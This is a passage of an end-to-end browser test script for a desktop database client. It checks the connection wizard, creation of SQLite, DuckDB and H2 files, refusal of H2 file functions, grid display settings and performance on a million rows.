  for (const mark of marks) assert.ok(mark.img ? mark.loaded : mark.icon, `${mark.name}: ${JSON.stringify(mark)}`);
  for (const name of ["Trino", "Neo4j", "libSQL / Turso", "YugabyteDB", "Valkey", "Arrow Flight SQL", "Meilisearch"]) {
    assert.ok(marks.find((mark) => mark.name.startsWith(name))?.img, `${name} shows a mark`);
  }
  for (const name of ["Databend", "TDengine", "CSV / Parquet folder"]) {
    assert.ok(marks.find((mark) => mark.name.startsWith(name))?.icon, `${name} shows the neutral icon`);
  }
  await shot("12a-add-connection-catalog");
  {
    // The analytical engines, where most new marks are, in both themes.
    await wizard.getByRole("heading", { name: "Analytical" }).evaluate((heading) => heading.scrollIntoView({ block: "start" }));
    await darkShot("sdb-363-engine-marks-dark");
    const back = await lookOf("light");
    await shot("sdb-363-engine-marks-light");
    await back();
  }
  // A named kind keeps the picker mark after saving, and a folder keeps its folder icon.
  {
    const markCases = [
      { picker: "CockroachDB", name: "Marked CockroachDB", selector: ".engine-mark", field: "Host", value: "localhost" },
      { picker: "CSV / Parquet folder", name: "Marked file folder", selector: ".engine-icon-fallback svg", field: "Folder", value: join(demo, "data") },
    ];
    const recorded = [];
    for (const spec of markCases) {
      const card = wizard.locator(".engine-card", { hasText: spec.picker });
      const mark = await card.locator(spec.selector).evaluate((element) => element.outerHTML);
      await card.click();
      await wizard.getByLabel("Name", { exact: true }).fill(spec.name);
      await wizard.getByRole("textbox", { name: spec.field, exact: true }).fill(spec.value);
      await wizard.getByRole("tab", { name: "Options" }).click();
      await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
      await wizard.getByRole("button", { name: "Save", exact: true }).click();
      await wizard.waitFor({ state: "detached" });
      const row = page.locator(".connection-row", { hasText: spec.name });
      assert.equal(await row.locator(spec.selector).evaluate(element => element.outerHTML), mark);
      recorded.push({ ...spec, mark });
      if (spec !== markCases.at(-1)) {
        await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
      }
    }
    await activities.getByRole("button", { name: "Processes", exact: true }).click();
    for (const spec of recorded) {
      const item = page.locator(".process-connection", { hasText: spec.name });
      assert.equal(await item.locator(spec.selector).evaluate(element => element.outerHTML), spec.mark);
    }
    await activities.getByRole("button", { name: "Connections", exact: true }).click();
    for (const spec of recorded) {
      await (await connectionMenu(spec.name)).getByRole("menuitem", { name: "Delete…" }).click();
      const dialog = page.getByRole("dialog", { name: "Delete connection?" });
      await dialog.getByRole("button", { name: "Delete connection", exact: true }).click();
      await dialog.waitFor({ state: "detached" });
    }
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    wizard = page.getByRole("dialog", { name: "Add connection" });
    // DBeaver explicitly saved the named driver. The preview needs no database connection.
    const source = join(userDir, "mark-import");
    const directory = join(source, "General", ".dbeaver");
    mkdirSync(directory, { recursive: true });
    writeFileSync(join(directory, "data-sources.json"), JSON.stringify({
      connections: { fixture: {
        provider: "postgresql", driver: "postgres-cockroach-jdbc", name: "CockroachDB import fixture",
        configuration: { host: "localhost", port: "26257", database: "defaultdb" },
      } },
    }));
    await page.evaluate((dir) => (window.__spelaionImportDirs = { dbeaver: dir }), source);
    await wizard.getByRole("button", { name: "Import connections from another client…" }).click();
    await wizard.getByRole("button", { name: "Import from DBeaver", exact: true }).click();
    const preview = wizard.getByRole("listitem").filter({ hasText: "CockroachDB import fixture" });
    assert.equal(await preview.locator(".engine-mark").evaluate(element => element.outerHTML), recorded[0].mark);
    // Back to the list of clients, then back to the engines.
    await wizard.getByRole("button", { name: "Back", exact: true }).click();
    await wizard.getByRole("list", { name: "Clients to import from" }).waitFor();
    await wizard.getByRole("button", { name: "Back", exact: true }).click();
    await page.evaluate(() => delete window.__spelaionImportDirs);
  }
  // A connection URL fills the form (password included, only in the form), then back.
  await wizard.getByRole("textbox", { name: "Or paste a connection URL" }).fill("jdbc:mysql://reports.example.com:3307/sales?user=reader&password=s%26cret&sslMode=VERIFY_IDENTITY");
  await wizard.getByRole("button", { name: "Use URL" }).click();
  let urlForm = page.locator(".modal.wizard");
  await urlForm.getByRole("heading", { name: "New MySQL connection" }).waitFor();
  assert.equal(await urlForm.getByLabel("Host", { exact: true }).inputValue(), "reports.example.com");
  assert.equal(await urlForm.getByLabel("Port", { exact: true }).inputValue(), "3307");
  assert.equal(await urlForm.getByLabel("Database", { exact: true }).inputValue(), "sales");
  assert.equal(await urlForm.getByLabel("User", { exact: true }).inputValue(), "reader");
  assert.equal(await urlForm.getByLabel("Password", { exact: true }).inputValue(), "s&cret");
  assert.equal(await urlForm.getByLabel("Name", { exact: true }).inputValue(), "sales");
  await shot("12a1-connection-url");
  await urlForm.getByRole("button", { name: "Back", exact: true }).click();
  wizard = page.getByRole("dialog", { name: "Add connection" });
  // SDB-325: agents can only read on an engine whose writes the core cannot run (ClickHouse),
  // and the form says so instead of offering writes that would all fail.
  await wizard.getByRole("searchbox").fill("ClickHouse");
  await wizard.locator(".engine-card", { hasText: "ClickHouse" }).click();
  const clickhouseForm = page.locator(".modal.wizard");
  await clickhouseForm.getByRole("heading", { name: "New ClickHouse connection" }).waitFor();
  await clickhouseForm.getByRole("tab", { name: "Options" }).click();
  await clickhouseForm.getByRole("checkbox", { name: "Expose to AI agents" }).check();
  const clickhouseAgents = clickhouseForm.getByLabel("Agents can", { exact: true });
  assert.equal(await clickhouseAgents.isDisabled(), true);
  assert.equal(await clickhouseAgents.inputValue(), "deny");
  await clickhouseForm.getByText("Writes from agents are not available for this engine yet", { exact: false }).waitFor();
  await shot("12a2-clickhouse-agents-read-only");
  await clickhouseForm.getByRole("tab", { name: "Main" }).click();
  await clickhouseForm.getByRole("button", { name: "Back", exact: true }).click();
  wizard = page.getByRole("dialog", { name: "Add connection" });
  await wizard.getByRole("searchbox").fill("");
  await wizard.getByRole("textbox", { name: "Or paste a connection URL" }).fill("redis://cache:6379");
  await wizard.getByRole("button", { name: "Use URL" }).click();
  await wizard.getByRole("alert").filter({ hasText: "not a connection URL" }).waitFor();
  await wizard.getByRole("searchbox").fill("lite");
  assert.equal(await wizard.locator(".engine-card").count(), 1);
  await wizard.locator(".engine-card", { hasText: "SQLite" }).click();
  wizard = page.locator(".modal.wizard");
  await wizard.getByRole("heading", { name: "New SQLite connection" }).waitFor();
  // SQLite has no SSL tab; SSH is for a file on a server (ADR-018).
  assert.deepEqual(await wizard.getByRole("tab").allTextContents(), ["Main", "SSH", "Session", "Options"]);
  await wizard.getByLabel("Name", { exact: true }).fill("Shop copy");
  await wizard.getByLabel("File", { exact: true }).fill(join(demo, "data", "shop.db"));
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  // A description over two lines: the tooltip of the connection, written to its file.
  const shopCopyDescription = "Copy of the demo shop.\nFor trying things out.";
  await wizard.getByLabel("Description", { exact: true }).fill(`  ${shopCopyDescription}\n`);
  // Tags as chips: a comma or Enter adds one, a repeat in another case is not added twice.
  // A box with suggestions (`list`) is a combobox.
  const tagBox = wizard.getByRole("combobox", { name: "Tags", exact: true });
  await tagBox.pressSequentially("demo,");
  await tagBox.fill("Testing");
  await tagBox.press("Enter");
  await tagBox.fill("DEMO");
  await tagBox.press("Enter");
  assert.deepEqual(await wizard.locator(".tag-chip").allTextContents(), ["demo", "Testing"]);
  // Enter in the tag box added a tag: it did not submit the form.
  await wizard.getByRole("heading", { name: "New SQLite connection" }).waitFor();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · 3\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  await page.locator(".connection-row", { hasText: "Shop copy" }).waitFor();
  assert.equal(
    await page.locator(".connection-row", { hasText: "Shop copy" }).locator(".label").getAttribute("title"),
    `${shopCopyDescription}\n\n~/shop-copy\nNot connected\nTags: demo, Testing`,
  );
  const shopCopyFile = readFileSync(join(userDir, "connections", "shop-copy.toml"), "utf8");
  assert.match(shopCopyFile, /Copy of the demo shop\.\nFor trying things out\./);
  assert.match(shopCopyFile, /tags = \[\s*"demo",\s*"Testing",?\s*\]/);
  // Tags next to the name; a click filters the explorer to the connections that have it.
  const shopCopyRow = page.locator(".connection-row", { hasText: "Shop copy" });
  assert.deepEqual(await shopCopyRow.locator(".connection-tag").allTextContents(), ["#demo", "#Testing"]);
  const allConnections = await page.locator(".connection-row").count();
  assert.ok(allConnections > 1);
  await shopCopyRow.locator(".connection-tag", { hasText: "#demo" }).click();
  const tagFilter = page.getByRole("group", { name: "Filter connections by tag" });
  await tagFilter.getByRole("button", { name: "#demo" }).waitFor();
  assert.equal(await tagFilter.getByRole("button", { name: "#demo" }).getAttribute("aria-pressed"), "true");
  assert.equal(await tagFilter.getByRole("button", { name: "#Testing" }).getAttribute("aria-pressed"), "false");
  await page.waitForFunction(() => document.querySelectorAll(".connection-row").length === 1);
  assert.deepEqual(await page.locator(".connection-row .label").allTextContents(), ["Shop copy"]);
  await shot("12a0-filter-by-tag");
  // Off again from the filter's chip; closing the quick filter forgets the tags.
  await tagFilter.getByRole("button", { name: "#demo" }).click();
  await page.waitForFunction((n) => document.querySelectorAll(".connection-row").length === n, allConnections);
  assert.equal(await page.locator(".connection-row").count(), allConnections);
  await tagFilter.getByRole("button", { name: "#Testing" }).click();
  assert.deepEqual(await page.locator(".connection-row .label").allTextContents(), ["Shop copy"]);
  // Escape on the empty filter closes it.
  await page.getByRole("searchbox", { name: "Filter the explorer" }).focus();
  await page.keyboard.press("Escape");
  await tagFilter.waitFor({ state: "detached" });
  assert.equal(await page.locator(".connection-row").count(), allConnections);
  panel = await newQuery("Shop copy", "select count(*) as n from product;");
  assert.equal(
    await panel.locator("select").first().locator("option", { hasText: "Shop copy" }).getAttribute("title"),
    `${shopCopyDescription}\n\n~/shop-copy`,
  );
  assert.equal(await panel.locator("select").first().getAttribute("title"), `${shopCopyDescription}\n\n~/shop-copy`);
  await run(panel);
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();

  // A new SQLite database: the core creates the file and never overwrites it.
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card", { hasText: "SQLite" }).click();
  const newDb = join(userDir, "scratch.sqlite");
  await page.evaluate((target) => (window.__spelaionSavePath = target), newDb);
  await wizard.getByRole("button", { name: "New database…" }).click();
  const fileInput = wizard.getByLabel("File", { exact: true });
  await page.waitForFunction(([el, value]) => el.value === value, [await fileInput.elementHandle(), newDb]);
  assert.equal(await fileInput.inputValue(), newDb);
  assert.equal(await wizard.getByLabel("Name", { exact: true }).inputValue(), "scratch");
  assert.ok(readFileSync(newDb).subarray(0, 16).equals(Buffer.from("SQLite format 3\0")));
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · 3\./ }).waitFor();
  await wizard.getByRole("button", { name: "New database…" }).click();
  await wizard.getByRole("alert").filter({ hasText: "already exists: a new database never replaces a file" }).waitFor();
  await shot("12a2-new-sqlite-database");
  // Tags already used by other connections are suggested.
  await wizard.getByRole("tab", { name: "Options" }).click();
  const suggested = await wizard.locator(".tag-input datalist option").evaluateAll((options) => options.map((o) => o.value));
  assert.deepEqual(suggested, ["demo", "Testing"]);
  await page.evaluate(() => delete window.__spelaionSavePath);
  await wizard.getByRole("button", { name: "Cancel", exact: true }).click();
  await wizard.waitFor({ state: "detached" });

  step("DuckDB: a new database file, nested types as DuckDB writes them, two tabs on one file");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card", { hasText: "DuckDB" }).click();
  const duckDb = join(userDir, "analytics.duckdb");
  await page.evaluate((target) => (window.__spelaionSavePath = target), duckDb);
  await wizard.getByRole("button", { name: "New database…" }).click();
  const duckFile = wizard.getByLabel("File", { exact: true });
  await page.waitForFunction(([el, value]) => el.value === value, [await duckFile.elementHandle(), duckDb]);
  assert.equal(await duckFile.inputValue(), duckDb);
  assert.equal(await wizard.getByLabel("Name", { exact: true }).inputValue(), "analytics");
  await page.evaluate(() => delete window.__spelaionSavePath);
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · v\d+\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  await page.locator(".connection-row", { hasText: "analytics" }).waitFor();
  assert.match(readFileSync(join(userDir, "connections", "analytics.toml"), "utf8"), /engine = "duckdb"/);
  panel = await newQuery(
    "analytics",
    "create table sales as select range as id, [range, range * 2] as pair, {'city': 'Madrid'} as place from range(3);\nselect * from sales order by id;",
  );
  await run(panel);
  await panel.locator(ROWS, { hasText: "3 rows" }).waitFor();
  await shot("12a3-duckdb");
  {
    // One-color marks follow the theme (ADR-099): each is painted in marks.json's color for
    // the theme, here in the explorer; PostgreSQL's multicolored file shows in the light theme
    // only (ADR-103).
    const tints = JSON.parse(readFileSync(join(import.meta.dirname, "../src/assets/engines/marks.json"), "utf8")).tints;
    const rgb = (hex) => `rgb(${[1, 3, 5].map((i) => parseInt(hex.slice(i, i + 2), 16)).join(", ")})`;
    const duckRow = page.locator(".connection-row", { hasText: "analytics" });
    await duckRow.locator(".label").click();
    assert.ok(await markDrawn(duckRow.locator(".engine-mark")));
    const postgresMark = page.locator('.connection-row:has-text("Postgres (Docker)") .engine-mark');
    assert.ok(await markDrawn(postgresMark));
    const themeBefore = await page.evaluate(() => document.documentElement.dataset.theme);
    for (const theme of ["dark", "light"]) {
      await lookOf(theme);
      assert.equal(await duckRow.locator(".engine-mark").evaluate((mark) => getComputedStyle(mark).backgroundColor), rgb(tints.duckdb[theme]));
      const postgres = await postgresMark.evaluate((mark) => {
        const style = getComputedStyle(mark);
        return { file: style.backgroundImage, color: style.backgroundColor };
      });
      if (theme === "light") assert.match(postgres.file, /postgresql-original/);
      else assert.deepEqual(postgres, { file: "none", color: rgb(tints.postgres.dark) });
      await shot(`sdb-578-explorer-marks-${theme}`);
    }
    await lookOf(themeBefore);
  }
  // Needs (e2e/steps.mjs): into the DuckDB connection analytics.
  step("copy to another connection: Shop's orders into the DuckDB file, columns mapped, the statements shown, the rows copied (ADR-069)", { needs: ["DuckDB: a new database file, nested types as DuckDB writes them, two tabs on one file"] });
  {
    // Reached through the explorer's tree: the palette lists only objects of open schemas, and
    // by now every connection is collapsed. Each lookup stays inside its connection's node.
    const expand = async (button) => {
      await button.waitFor();
      if ((await button.getAttribute("aria-expanded")) !== "true") await button.click();
    };
    const tableIn = async (connectionName, table) => {
      const node = page.locator(".connection-row", { hasText: connectionName }).locator("xpath=..");
      await expand(node.getByRole("button", { name: `Expand or collapse ${connectionName}`, exact: true }));
      await expand(node.getByRole("button", { name: "Expand or collapse schema main", exact: true }));
      await expand(node.getByRole("button", { name: "Expand or collapse Tables", exact: true }));
      const row = node.getByRole("button", { name: `Expand or collapse ${table}`, exact: true });
      await row.waitFor();
      return row;
    };
    await (await tableIn("Shop (SQLite)", "orders")).click({ button: "right" });
    await page.getByRole("menuitem", { name: "Copy to another connection…" }).click();
    const copyDialog = page.getByRole("dialog", { name: /^Copy main\.orders from Shop/ });
    await copyDialog.waitFor();
    const connection = copyDialog.getByLabel("Connection");
    const analytics = await connection.locator("option", { hasText: "analytics" }).first().getAttribute("value");
    await connection.selectOption(analytics);
    // Its schemas come once the copy's session to the file is open; the table goes into main.
    const targetSchema = copyDialog.locator("label.field", { hasText: /^Schema/ }).locator("select");
    await targetSchema.locator("option", { hasText: "main" }).waitFor({ state: "attached" });
    await targetSchema.selectOption("main");
    await copyDialog.getByRole("textbox", { name: "New table", exact: true }).fill("orders_copy_smoke");
    await copyDialog.getByRole("button", { name: "Next", exact: true }).click();
    // Each column's type there and here, and what runs, shown before anything does.
    const columns = copyDialog.getByRole("region", { name: "Columns" });
    await columns.getByRole("checkbox", { name: "Copy id", exact: true }).waitFor();
    await copyDialog.locator("pre.import-sql", { hasText: "CREATE TABLE" }).waitFor();
    // DuckDB commits in batches: the plan asks how many rows each holds (ClickHouse's would say
    // the rows are kept whole instead, SDB-512).
    await copyDialog.getByRole("textbox", { name: "Commit every (rows)", exact: true }).waitFor();
    assert.equal(await copyDialog.getByText(/^The rows load into a table of their own/).count(), 0);
    await shot("sdb-35-copy-review");
    await copyDialog.getByRole("button", { name: "Copy", exact: true }).click();
    await copyDialog.getByRole("status").filter({ hasText: /rows? copied to orders_copy_smoke/ }).waitFor({ timeout: 30_000 });
    await shot("sdb-35-copy-done");
    await copyDialog.getByRole("button", { name: "Close", exact: true }).click();
    await copyDialog.waitFor({ state: "detached" });
    // The new table is in the DuckDB file's tree (the copy refreshed it), and goes away again
    // through the explorer's own drop.
    await (await tableIn("analytics", "orders_copy_smoke")).click({ button: "right" });
    await page.getByRole("menuitem", { name: "Drop…" }).click();
    const dropCopy = page.getByRole("dialog", { name: "Drop orders_copy_smoke?" });
    await dropCopy.getByRole("button", { name: "Drop", exact: true }).click();
    await dropCopy.waitFor({ state: "detached" });
    // Both connections collapsed again, as the steps after this one found them.
    for (const connectionName of ["analytics", "Shop (SQLite)"]) {
      const toggle = page.getByRole("button", { name: `Expand or collapse ${connectionName}`, exact: true });
      if ((await toggle.getAttribute("aria-expanded")) === "true") await toggle.click();
    }
  }

  step("H2 through the JDBC bridge (ADR-059): a new database file, the form's note, a table written and read, a stored file function refused (ADR-093)");
  {
    // The bridge runs in this machine's Java runtime (17 or later), as a user's would.
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    wizard = page.locator(".modal.wizard");
    await wizard.locator(".engine-card", { hasText: "H2 (through JDBC)" }).click();
    await wizard.getByText(/^Opened through SpelaionDB's JDBC bridge, which needs Java 17 or later/).waitFor();
    const h2Db = join(userDir, "inventory.mv.db");
    await page.evaluate((target) => (window.__spelaionSavePath = target), h2Db);
    await wizard.getByRole("button", { name: "New database…" }).click();
    const h2File = wizard.getByLabel("File", { exact: true });
    await page.waitForFunction(([el, value]) => el.value === value, [await h2File.elementHandle(), h2Db]);
    assert.equal(await h2File.inputValue(), h2Db);
    assert.ok(existsSync(h2Db), "the bridge made the H2 file");
    // `inventory.mv.db` is the database `inventory`.
    assert.equal(await wizard.getByLabel("Name", { exact: true }).inputValue(), "inventory");
    await page.evaluate(() => delete window.__spelaionSavePath);
    await wizard.getByRole("tab", { name: "Options" }).click();
    await wizard.getByText(/^Read-only mode and agents are not available for this engine yet/).waitFor();
    await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
    await wizard.getByRole("button", { name: "Test connection" }).click();
    await wizard.locator(".test-result", { hasText: /Connected · H2 2\./ }).waitFor({ timeout: 60_000 });
    await wizard.getByRole("button", { name: "Save", exact: true }).click();
    await wizard.waitFor({ state: "detached" });
    await page.locator(".connection-row", { hasText: "inventory" }).waitFor();
    assert.match(readFileSync(join(userDir, "connections", "inventory.toml"), "utf8"), /engine = "h2"/);
    const h2Panel = await newQuery(
      "inventory",
      "create table parts (id int primary key, name varchar(40), price decimal(8, 2));\ninsert into parts values (1, 'Bolt; M6', 0.25), (2, 'Nut', 0.10);\nselect * from parts order by id;",
    );
    await run(h2Panel);
    await h2Panel.locator(ROWS, { hasText: "2 rows" }).waitFor({ timeout: 60_000 });
    // The `;` inside the string stayed in it: the core split the script with H2's rules. The
    // grid draws its cells; the active one is read through its accessible name.
    const h2Grid = h2Panel.getByRole("grid");
    await h2Grid.focus();
    await h2Grid.getByRole("gridcell", { name: /^Row 1, ID \(.*\): 1$/ }).waitFor();
    await page.keyboard.press("ArrowRight");
    await h2Grid.getByRole("gridcell", { name: /^Row 1, NAME \(.*\): Bolt; M6$/ }).waitFor();
    await shot("12a4-h2-jdbc");
    // H2's own file functions are refused, typed as here or stored in a view (ADR-093).
    await replaceQuery(h2Panel, "select file_read('" + h2Db.replaceAll("\\", "/") + "') as bytes;");
    await run(h2Panel);
    await h2Panel.getByText(/SpelaionDB's JDBC bridge reads and writes no file/).first().waitFor({ timeout: 30_000 });
  }

  // Needs (e2e/steps.mjs): on the DuckDB connection analytics.
  step("grid look: booleans as checkboxes and NULL drawn empty, from Settings", { needs: ["DuckDB: a new database file, nested types as DuckDB writes them, two tabs on one file"] });
  {
    const looks = await newQuery("analytics", "select true as yes, false as no, cast(null as varchar) as nothing;");
    await run(looks);
    await looks.locator(ROWS, { hasText: "1 row" }).waitFor();
    const [yesW, noW] = (await looks.locator(".grid-scroller").getAttribute("data-column-widths")).split(",").map(Number);
    const ROW_NUM = 52;
    const middle = 34 + 12;
    const yesCentre = ROW_NUM + yesW / 2;
    const nothingX = ROW_NUM + yesW + noW;
    const nullInk = () => inked(looks, nothingX + 4, middle - 6, nothingX + 40, middle + 6);
    // Text by default: "true" starts on the left, the middle of the cell is empty.
    const bg = await pixel(looks, yesCentre + 30, middle);
    assert.equal(await pixel(looks, yesCentre - 3, middle + 3), bg);
    assert.ok((await nullInk()) > 0, "NULL is written");
    await setGridLook({ boolCheckboxes: true, nullText: false });
    assert.notEqual(await pixel(looks, yesCentre - 3, middle + 3), bg, "a ticked checkbox in the middle of true");
    assert.equal(await nullInk(), 0, "NULL drawn empty");
    await shot("12a4-grid-checkboxes");
    await setGridLook({ boolCheckboxes: false, nullText: true });
    await page.keyboard.press("Control+w");
  }

  // Needs (e2e/steps.mjs): on the DuckDB connection analytics.
  step("value display: a date and number format and a time zone from Settings; copies keep the database's text unless asked (SDB-385)", { needs: ["DuckDB: a new database file, nested types as DuckDB writes them, two tabs on one file"] });
  {
    const shownPanel = await newQuery("analytics", "select timestamptz '2026-11-16 20:07:16+00' as at, date '2026-11-16' as day, 1234567.89::decimal(12,2) as amount;");
    await run(shownPanel);
    await shownPanel.locator(ROWS, { hasText: "1 row" }).waitFor();
    const shownGrid = shownPanel.locator(".grid-scroller");
    const ROW_NUM = 52;
    const middle = 34 + 12;
    const cellPoint = async (col) => {
      const widths = (await shownGrid.getAttribute("data-column-widths")).split(",").map(Number);
      const box = await shownGrid.boundingBox();
      return { x: box.x + ROW_NUM + widths.slice(0, col).reduce((a, b) => a + b, 0) + 12, y: box.y + middle };
    };
    // Ctrl+C: the database's own text, whatever the grid shows.
    const copyStored = async (col) => {
      const at = await cellPoint(col);
      const before = await page.evaluate(() => window.__copied.length);
      await page.mouse.click(at.x, at.y);
      await page.keyboard.press("Control+c");
      return (await copied(before + 1)).trimEnd();
    };
    const cellMenu = shownPanel.locator(".result-grid-menu");
    const copyMenu = shownPanel.getByRole("menu", { name: "Copy", exact: true });
    const openCopyMenu = async (col) => {
      const at = await cellPoint(col);
      await page.mouse.click(at.x, at.y);
      await page.mouse.click(at.x, at.y, { button: "right" });
      await cellMenu.getByRole("menuitem", { name: "Copy ▸" }).hover();
      await copyMenu.waitFor();
    };
    // "Copy as displayed": what the grid shows, only when the user picks it.
    const copyShown = async (col) => {
      const before = await page.evaluate(() => window.__copied.length);
      await openCopyMenu(col);
      await copyMenu.getByRole("menuitem", { name: "Copy as displayed", exact: true }).click();
      return (await copied(before + 1)).trimEnd();
    };
    const stored = ["2026-11-16 20:07:16+00", "2026-11-16", "1234567.89"];
    for (const [col, text] of stored.entries()) assert.equal(await copyStored(col), text);
    // Hovering a time value says it in UTC, from the core's conversion (SDB-632); a date or a
    // number says nothing, and the tooltip follows the pointer from cell to cell.
    {
      const hoverTitle = async (col) => {
        const at = await cellPoint(col);
        await page.mouse.move(at.x, at.y);
        await page.waitForTimeout(100);
        return (await shownGrid.getAttribute("title")) ?? "";
      };
      assert.equal(await hoverTitle(0), "2026-11-16 20:07:16 UTC");
      assert.equal(await hoverTitle(1), "");
      assert.equal(await hoverTitle(2), "");
      assert.equal(await hoverTitle(0), "2026-11-16 20:07:16 UTC");
    }
    // By default every value is as the database prints it: there is nothing else to copy.
    await openCopyMenu(0);
    assert.equal(await copyMenu.getByRole("menuitem", { name: "Copy as displayed", exact: true }).count(), 0);
    await page.keyboard.press("Escape");
    await cellMenu.waitFor({ state: "detached" });
    // A date format, a number format and a time zone, in Settings.
    await withSettings("appearance", async (settings) => {
      const saved = (name, value) => page.waitForFunction(([n, v]) => {
        const input = document.querySelector(`[name="${n}"]`);
        return input && !input.matches(":disabled") && (input.type === "checkbox" ? String(input.checked) : input.value) === v;
      }, [name, value]);
      await settings.locator('input[name="displayAsStored"]').click();
      await saved("displayAsStored", "false");
      await settings.locator('select[name="display-date"]').selectOption("%d/%m/%Y");
      await saved("display-date", "%d/%m/%Y");
      await settings.locator('select[name="display-numbers"]').selectOption("dot-comma");
      await saved("display-numbers", "dot-comma");
      // A pattern a date cannot be printed with is refused by the core, and nothing changes.
      await settings.locator('select[name="display-date"]').selectOption("custom");
      const pattern = settings.locator('input[name="display-date-pattern"]');
      await pattern.fill("%H:%M");
      await pattern.press("Enter");
      await settings.getByRole("alert").filter({ hasText: "Could not save the format" }).waitFor();
      await page.waitForFunction(() => document.querySelector('input[name="display-date-pattern"]')?.value === "%d/%m/%Y");
      // A zone that does not exist is refused too; Madrid's is saved.
      const zone = settings.locator('input[name="display-time-zone"]');
      await zone.fill("Mars/Olympus");
      await zone.press("Enter");
      await settings.getByRole("alert").filter({ hasText: "Mars/Olympus" }).waitFor();
      await zone.fill("Europe/Madrid");
      await zone.press("Enter");
      await settings.getByRole("alert").waitFor({ state: "detached" });
      await shot("12a5-value-display-settings");
    });
    // The grid shows the values in the new format …
    const shown = ["2026-11-16 21:07:16 +01:00", "16/11/2026", "1.234.567,89"];
    let first = "";
    for (let i = 0; i < 20 && first !== shown[0]; i++) {
      first = await copyShown(0);
      if (first !== shown[0]) await page.waitForTimeout(250);
    }
    for (const [col, text] of shown.entries()) assert.equal(await copyShown(col), text);
    // … and a plain copy is still the database's text: 20:07 UTC, shown as 21:07 in Madrid.
    for (const [col, text] of stored.entries()) assert.equal(await copyStored(col), text);
    await shot("12a5-value-display-light");
    await setTheme("dark", "dark");
    await shot("12a5-value-display-dark");
    await setTheme("light", "light");
    // Colors by type and a bigger font are the grid's own settings.
    await setGridLook({ colorize: true });
    await shot("12a5-value-display-colors");
    await setGridLook({ colorize: false });
    // Back to how the database prints it: the format stays saved, and is not applied.
    await withSettings("appearance", async (settings) => {
      await settings.locator('input[name="displayAsStored"]').click();
      await page.waitForFunction(() => document.querySelector('input[name="displayAsStored"]')?.checked === true && document.querySelector('select[name="display-date"]')?.disabled === true);
    });
    await openCopyMenu(1);
    assert.equal(await copyMenu.getByRole("menuitem", { name: "Copy as displayed", exact: true }).count(), 0);
    await page.keyboard.press("Escape");
    await cellMenu.waitFor({ state: "detached" });
    assert.equal(await copyStored(1), "2026-11-16");
    await page.keyboard.press("Control+w");
  }

  // Needs (e2e/steps.mjs): on the DuckDB connection analytics.
  step("a million rows: select, find, sort, filter by value and copy a column, the UI painting all along", { needs: ["DuckDB: a new database file, nested types as DuckDB writes them, two tabs on one file"] });
  {
    const big = await newQuery(
      "analytics",
      "select range as id, 'item ' || range as name, range * 1.5 as price, range % 7 = 0 as lucky from range(1000000) limit 1000000;",
    );
    const timings = {};
    let measured = await longestFrameGap(async () => {
      await run(big);
      await big.locator(ROWS, { hasText: "1,000,000 rows" }).waitFor({ timeout: 120_000 });
    });
    timings.load = measured;
    const grid = big.locator(".grid-scroller");
    const box = await grid.boundingBox();
    const rowNum = 9 * 8 + 12; // "1,000,000" in the row-number gutter
    const widths = async () => (await grid.getAttribute("data-column-widths")).split(",").map(Number);
    const status = big.locator(".grid-selection");
    // Scrolling to the middle and the end.
    timings.scroll = await longestFrameGap(async () => {
      for (const at of [0.5, 1]) {
        await grid.evaluate((el, f) => (el.scrollTop = (el.scrollHeight - el.clientHeight) * f), at);
        await page.waitForTimeout(300);
      }
      await grid.evaluate((el) => (el.scrollTop = 0));
      await page.waitForTimeout(200);
    });
    await page.mouse.click(box.x + rowNum + 20, box.y + 34 + 12);
    timings.selectAll = await longestFrameGap(async () => {
      await page.keyboard.press("Control+a");
      await status.getByText("All 1,000,000 rows selected", { exact: true }).waitFor();
      await page.keyboard.press("Control+End");
      await status.getByText("1 cell selected", { exact: true }).waitFor();
      await page.keyboard.press("Control+Shift+Home");
      await status.getByText("All 1,000,000 rows selected", { exact: true }).waitFor();
    });
    await page.mouse.click(box.x + rowNum + 20, box.y + 34 + 12);
    // Find: the core reads every cell of the million rows.
    await page.keyboard.press("Control+f");
    const bar = big.getByRole("search", { name: "Find in results" });
    timings.find = await longestFrameGap(async () => {
      await bar.getByRole("searchbox").fill("item 99999");
      // Only names hold "item": 99999 and 999990–999999.
      await bar.getByRole("status").getByText("1 of 11", { exact: true }).waitFor({ timeout: 60_000 });
    });
    await bar.getByRole("searchbox").focus();
    await page.keyboard.press("Escape");
    await grid.evaluate((el) => (el.scrollTop = 0));
    // Sort in the core by a header click, then back.
    const [idW, nameW] = await widths();
    timings.sort = await longestFrameGap(async () => {
      await page.mouse.click(box.x + rowNum + idW + nameW + 20, box.y + 18);
      await big.locator('.grid-scroller[aria-label="Result with 1,000,000 rows, sorted by price, ascending"]').waitFor({ timeout: 60_000 });
      await page.mouse.click(box.x + rowNum + idW + nameW + 20, box.y + 18);
      await big.locator('.grid-scroller[aria-label="Result with 1,000,000 rows, sorted by price, descending"]').waitFor({ timeout: 60_000 });
      await page.mouse.click(box.x + rowNum + idW + nameW + 20, box.y + 18);
      await big.locator('.grid-scroller[aria-label="Result with 1,000,000 rows"]').waitFor({ timeout: 60_000 });
    });
    // Filter by this value: name contains "item 12345" (12345 and 123450–123459).
    timings.filter = await longestFrameGap(async () => {
      await grid.evaluate((el) => (el.scrollTop = 24 * 12_345));
